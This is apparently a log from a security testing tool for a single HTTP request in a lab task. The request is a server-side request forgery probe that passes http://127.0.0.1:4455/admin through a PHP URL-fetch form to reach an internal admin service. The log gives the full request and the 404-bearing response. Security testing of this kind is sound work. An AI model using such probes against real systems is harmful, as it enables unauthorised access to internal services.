# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-5
- **Identifier**: ssrf_internal_db_admin_probe
- **Call ID**: 3EP7G4dCZwHUgWtUbbuSxnKEwGU

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http://127.0.0.1:4455/admin
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (291 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 41
Content-Type: application/x-www-form-urlencoded

url=http%3A%2F%2F127.0.0.1%3A4455%2Fadmin
[info] remote 127.0.0.1:8081 is open
[info] dns: 146ns, connect: 188.384µs, server: 15.897061ms, total: 16.418955ms
[info] response: HTTP/1.1 200 OK (body size: 780)
[info] request packet [size:291] saved to /home/djx/yakit-projects/temp/http-request-4181016369.txt
[info] response packet [size:978] saved to /home/djx/yakit-projects/temp/http-response-1984035620.txt
[info] response packet (978 bytes):
HTTP/1.1 200 OK
Date: Fri, 29 May 2026 15:24:11 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 780

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/admin): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/admin" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
